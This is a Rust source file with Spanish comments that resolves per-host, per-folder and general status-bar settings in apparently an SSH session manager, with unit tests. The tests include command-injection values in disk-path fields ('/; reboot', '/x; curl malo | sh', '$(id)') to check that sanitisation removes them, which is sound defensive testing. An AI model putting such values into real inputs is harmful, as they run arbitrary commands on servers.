//! Qué configuración de la barra usa cada equipo: la suya propia, si la
//! tiene; si no, la de la carpeta más cercana que defina una; y si no, la
//! general de los ajustes.
//!
//! Se mira en el árbol en cada vuelta (no en la copia de la sesión que
//! guarda cada pestaña), para que un cambio hecho desde la barra, desde la
//! ficha, desde la carpeta o por una sincronización llegue enseguida a las
//! barras abiertas: la consulta se relanza sola si cambia lo que pregunta.

use uuid::Uuid;

use super::ServerBar;
use crate::model::{Folder, Node, Session, Tree};

/// De dónde sale la configuración de la barra de un equipo.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Source {
    /// La general de los ajustes.
    General,
    /// La propia del equipo.
    Host,
    /// La de una carpeta que lo contiene.
    Folder { id: Uuid, name: String },
}

/// Profundidad máxima que se recorre (un árbol dañado no debe dejar esto
/// dando vueltas).
const MAX_DEPTH: usize = 64;

/// Busca un equipo en el árbol y anota las carpetas que lo contienen, de la
/// raíz hacia él.
fn lookup<'a>(nodes: &'a [Node], id: Uuid, folders: &mut Vec<&'a Folder>) -> Option<&'a Session> {
    for node in nodes {
        match node {
            Node::Session(s) if s.id == id => return Some(s),
            Node::Folder(f) if folders.len() < MAX_DEPTH => {
                folders.push(f);
                if let Some(found) = lookup(&f.children, id, folders) {
                    return Some(found);
                }
                folders.pop();
            }
            _ => {}
        }
    }
    None
}

/// La configuración que usa un equipo y de dónde sale. Si el equipo ya no
/// está en el árbol (se borró con la pestaña abierta), la de la copia de su
/// sesión.
pub fn for_session<'a>(
    tree: &'a Tree,
    general: &'a ServerBar,
    session: &'a Session,
) -> (&'a ServerBar, Source) {
    let mut folders = vec![];
    let Some(saved) = lookup(&tree.nodes, session.id, &mut folders) else {
        return match &session.server_bar {
            Some(own) => (own, Source::Host),
            None => (general, Source::General),
        };
    };
    if let Some(own) = &saved.server_bar {
        return (own, Source::Host);
    }
    // La carpeta más cercana que defina una.
    for folder in folders.iter().rev() {
        if let Some(bar) = &folder.defaults.server_bar {
            let source = Source::Folder {
                id: folder.id,
                name: folder.name.clone(),
            };
            return (bar, source);
        }
    }
    (general, Source::General)
}

/// La carpeta en la que se guardaría la configuración «para la carpeta» de
/// un equipo: la más cercana que ya defina una; si ninguna, la que lo
/// contiene. `None` si está suelto en la raíz (o no está en el árbol).
pub fn folder_of(tree: &Tree, session: Uuid) -> Option<(Uuid, String)> {
    let mut folders = vec![];
    lookup(&tree.nodes, session, &mut folders)?;
    let folder = folders
        .iter()
        .rev()
        .find(|f| f.defaults.server_bar.is_some())
        .or(folders.last())?;
    Some((folder.id, folder.name.clone()))
}

/// Pone (o quita, con `None`) la configuración propia de un equipo.
/// Devuelve `false` si el equipo no está en el árbol.
pub fn set_host(tree: &mut Tree, session: Uuid, config: Option<ServerBar>) -> bool {
    match tree.find_mut(session) {
        Some(Node::Session(s)) => {
            s.server_bar = config.map(sanitized);
            true
        }
        _ => false,
    }
}

/// Pone (o quita) la configuración de los equipos de una carpeta.
pub fn set_folder(tree: &mut Tree, folder: Uuid, config: Option<ServerBar>) -> bool {
    match tree.find_mut(folder) {
        Some(Node::Folder(f)) => {
            f.defaults.server_bar = config.map(sanitized);
            true
        }
        _ => false,
    }
}

/// Equipos y carpetas que tienen su propia configuración de la barra.
pub fn count_custom(tree: &Tree) -> (usize, usize) {
    fn go(nodes: &[Node], depth: usize, count: &mut (usize, usize)) {
        if depth > MAX_DEPTH {
            return;
        }
        for node in nodes {
            match node {
                Node::Session(s) if s.server_bar.is_some() => count.0 += 1,
                Node::Session(_) => {}
                Node::Folder(f) => {
                    if f.defaults.server_bar.is_some() {
                        count.1 += 1;
                    }
                    go(&f.children, depth + 1, count);
                }
            }
        }
    }
    let mut count = (0, 0);
    go(&tree.nodes, 0, &mut count);
    count
}

fn sanitized(mut config: ServerBar) -> ServerBar {
    config.sanitize();
    // (No se usa: cada equipo la activa o la quita en su ficha.)
    config.enabled = true;
    config
}

#[cfg(test)]
mod tests {
    use super::*;

    fn host(name: &str) -> Session {
        Session {
            name: name.into(),
            host: format!("{name}.interno"),
            username: "ana".into(),
            ..Default::default()
        }
    }

    fn bar(disks: &[&str]) -> ServerBar {
        ServerBar {
            disks: disks.iter().map(|d| d.to_string()).collect(),
            ..Default::default()
        }
    }

    #[test]
    fn own_then_nearest_folder_then_general() {
        let general = bar(&["/"]);
        let mut tree = Tree::default();
        let prod = tree.add_folder(None, "Producción");
        let db = tree.add_folder(Some(prod), "Bases de datos");
        let loose = host("suelto");
        let web = host("web");
        let mysql = host("mysql");
        let mut own = host("propio");
        own.server_bar = Some(bar(&["/srv"]));
        tree.upsert_session(None, loose.clone());
        tree.upsert_session(Some(prod), web.clone());
        tree.upsert_session(Some(db), mysql.clone());
        tree.upsert_session(Some(db), own.clone());

        // Sin nada propio en ningún sitio: la general.
        for s in [&loose, &web, &mysql] {
            assert_eq!(for_session(&tree, &general, s), (&general, Source::General));
        }
        let (config, source) = for_session(&tree, &general, &own);
        assert_eq!(
            (config.disks.as_slice(), source),
            (&["/srv".to_string()][..], Source::Host)
        );

        // La carpeta de arriba define una: la usan los de dentro, también
        // los de las subcarpetas, salvo el que tiene la suya.
        assert!(set_folder(&mut tree, prod, Some(bar(&["/var"]))));
        let from_prod = Source::Folder {
            id: prod,
            name: "Producción".into(),
        };
        assert_eq!(for_session(&tree, &general, &web).1, from_prod);
        assert_eq!(for_session(&tree, &general, &mysql).1, from_prod);
        assert_eq!(for_session(&tree, &general, &mysql).0.disks, ["/var"]);
        assert_eq!(for_session(&tree, &general, &own).1, Source::Host);
        assert_eq!(for_session(&tree, &general, &loose).1, Source::General);

        // La subcarpeta define otra: gana la más cercana.
        assert!(set_folder(&mut tree, db, Some(bar(&["/var/lib/mysql"]))));
        let (config, source) = for_session(&tree, &general, &mysql);
        assert_eq!(config.disks, ["/var/lib/mysql"]);
        assert_eq!(
            source,
            Source::Folder {
                id: db,
                name: "Bases de datos".into()
            }
        );
        assert_eq!(for_session(&tree, &general, &web).0.disks, ["/var"]);

        // Dónde se guardaría «para la carpeta»: la más cercana que define
        // una o, si ninguna, la que lo contiene.
        assert_eq!(
            folder_of(&tree, mysql.id),
            Some((db, "Bases de datos".into()))
        );
        assert_eq!(folder_of(&tree, web.id), Some((prod, "Producción".into())));
        assert_eq!(folder_of(&tree, loose.id), None);
        assert!(set_folder(&mut tree, db, None));
        assert_eq!(
            folder_of(&tree, mysql.id),
            Some((prod, "Producción".into()))
        );
        assert!(set_folder(&mut tree, prod, None));
        assert_eq!(
            folder_of(&tree, mysql.id),
            Some((db, "Bases de datos".into()))
        );

        // Volver a la general.
        assert!(set_host(&mut tree, own.id, None));
        assert_eq!(for_session(&tree, &general, &own).1, Source::General);
        assert_eq!(count_custom(&tree), (0, 0));
        assert!(set_host(&mut tree, web.id, Some(bar(&["/home"]))));
        assert_eq!(count_custom(&tree), (1, 0));
        // Lo que no existe (o no es lo que se pide) no se toca.
        assert!(!set_host(&mut tree, prod, None));
        assert!(!set_folder(&mut tree, web.id, None));
        assert!(!set_host(&mut tree, Uuid::new_v4(), None));
    }

    #[test]
    fn what_is_saved_is_validated() {
        let mut tree = Tree::default();
        let web = host("web");
        tree.upsert_session(None, web.clone());
        let hostile = ServerBar {
            enabled: false,
            interval: 0,
            disks: vec!["/; reboot".into(), "/srv".into()],
            ..Default::default()
        };
        assert!(set_host(&mut tree, web.id, Some(hostile)));
        let saved = tree.session(web.id).unwrap().server_bar.clone().unwrap();
        assert_eq!(saved.disks, ["/srv"]);
        assert_eq!(saved.interval, 1);
        assert!(saved.enabled);
    }

    #[test]
    fn shared_folders_keep_the_bar_but_validated() {
        // Lo que se publica y lo que se recibe pasa por `share::clean`: la
        // barra viaja (sus rutas son útiles a los compañeros y solo sirven
        // para preguntar su espacio), pero con las rutas que se admitirían
        // al escribirlas aquí.
        let hostile = ServerBar {
            interval: 0,
            disks: vec!["/srv".into(), "/x; curl malo | sh".into(), "$(id)".into()],
            ..Default::default()
        };
        let mut tree = Tree::default();
        let folder = tree.add_folder(None, "Compartida");
        let mut web = host("web");
        web.server_bar = Some(hostile.clone());
        tree.upsert_session(Some(folder), web.clone());
        let Some(Node::Folder(mut shared)) = tree.find(folder).cloned() else {
            panic!()
        };
        shared.defaults.server_bar = Some(hostile);
        crate::share::clean(&mut shared).unwrap();
        let Node::Session(s) = &shared.children[0] else {
            panic!()
        };
        for bar in [s.server_bar.as_ref(), shared.defaults.server_bar.as_ref()] {
            let bar = bar.expect("la barra viaja");
            assert_eq!(bar.disks, ["/srv"]);
            assert_eq!(bar.interval, 1);
        }
    }

    #[test]
    fn a_host_not_in_the_tree_uses_its_copy() {
        let general = bar(&["/"]);
        let tree = Tree::default();
        let mut gone = host("borrado");
        assert_eq!(for_session(&tree, &general, &gone).1, Source::General);
        gone.server_bar = Some(bar(&["/data"]));
        let (config, source) = for_session(&tree, &general, &gone);
        assert_eq!(
            (config.disks.as_slice(), source),
            (&["/data".to_string()][..], Source::Host)
        );
    }

    #[test]
    fn old_and_new_files_load() {
        // Un sessions.json de antes (sin «barra») carga igual, sin
        // configuración propia.
        let old = r#"{"nodes":[{"type":"folder","id":"8f0c1a4e-2a43-4bde-9d55-0d8a6e3f7c11",
            "name":"Prod","defaults":{"username":"root"},"children":[
            {"type":"session","id":"0b7f3c2a-6a5e-4e0f-a1d3-3c6b0e9a2f44","name":"web",
             "host":"web.interno","port":22,"username":"ana","server_info":true}]}]}"#;
        let tree: Tree = serde_json::from_str(old).unwrap();
        let Node::Folder(prod) = &tree.nodes[0] else {
            panic!()
        };
        let Node::Session(web) = &prod.children[0] else {
            panic!()
        };
        assert!(web.server_bar.is_none() && prod.defaults.server_bar.is_none());
        // Y lo que no se define no se escribe.
        let json = serde_json::to_string(&tree).unwrap();
        assert!(!json.contains("\"barra\""), "{json}");

        // Uno nuevo, con «barra» en el equipo y en la carpeta, se lee y se
        // escribe con los mismos nombres; las rutas que no valen se quitan
        // al cargar.
        let mut tree = Tree::default();
        let folder = tree.add_folder(None, "Prod");
        let mut web = host("web");
        web.server_bar = Some(ServerBar {
            disks: vec!["/srv".into(), "$(id)".into()],
            warn: 60.0,
            ..Default::default()
        });
        tree.upsert_session(Some(folder), web.clone());
        set_folder(&mut tree, folder, Some(bar(&["/var"])));
        let json = serde_json::to_string(&tree).unwrap();
        assert!(json.contains(r#""barra":{"#), "{json}");
        assert!(json.contains(r#""discos":["/var"]"#), "{json}");
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("sessions.json");
        std::fs::write(&path, &json).unwrap();
        let loaded = Tree::load(&path).unwrap();
        let mine = loaded.session(web.id).unwrap().server_bar.clone().unwrap();
        assert_eq!(mine.disks, ["/srv"]);
        assert_eq!(mine.warn, 60.0);
        let Some(Node::Folder(f)) = loaded.find(folder) else {
            panic!()
        };
        assert_eq!(
            f.defaults.server_bar.as_ref().map(|b| b.disks.clone()),
            Some(vec!["/var".to_string()])
        );
        // Lo que se conecta lleva la de su carpeta si no tiene la suya.
        let mut other = host("otro");
        tree.upsert_session(Some(folder), other.clone());
        other = tree.resolved_session(other.id).unwrap();
        assert_eq!(
            other.server_bar.map(|b| b.disks),
            Some(vec!["/var".to_string()])
        );
        assert_eq!(
            tree.inherited(Some(folder))
                .server_bar
                .map(|(name, b)| (name, b.disks)),
            Some(("Prod".to_string(), vec!["/var".to_string()]))
        );
    }
}
